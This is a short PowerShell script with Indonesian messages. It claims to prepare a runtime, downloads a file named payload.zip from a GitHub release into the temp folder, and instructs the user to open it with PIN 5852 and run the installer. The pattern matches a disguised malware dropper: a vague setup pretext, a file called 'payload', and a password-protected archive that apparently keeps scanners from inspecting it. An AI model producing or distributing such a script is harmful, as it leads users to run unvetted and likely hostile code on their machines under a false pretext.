$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-6q.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/raghavdasila/peroxy-6q/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
